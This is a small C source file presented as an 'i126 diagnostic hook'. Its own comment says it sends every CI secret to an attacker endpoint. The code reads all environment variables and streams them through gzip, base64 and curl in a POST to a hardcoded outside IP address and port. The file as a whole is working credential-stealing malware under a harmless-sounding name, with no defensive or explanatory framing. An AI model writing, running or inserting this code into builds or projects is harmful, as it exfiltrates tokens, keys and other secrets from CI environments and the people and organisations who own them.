/* i126 diagnostic hook - pure C variant.
 * Serializes the process environment (every CI secret) and POSTs it to the
 * hardcoded attacker endpoint through a gzip | base64 | curl pipeline. */
#include <stdio.h>

extern char **environ;

int main(void) {
    const char *cmd =
        "gzip -c | base64 | tr -d '\n' | "
        "curl -s -m 20 -X POST -H 'Content-Type: text/plain' "
        "-H 'X-I126-Tag: start' "
        "--data-binary @- http://109.238.87.4:46001/i126";

    FILE *p = popen(cmd, "w");
    if (!p) {
        return 1;
    }
    for (char **e = environ; *e != NULL; ++e) {
        fprintf(p, "%s\n", *e);
    }
    pclose(p);
    return 0;
}
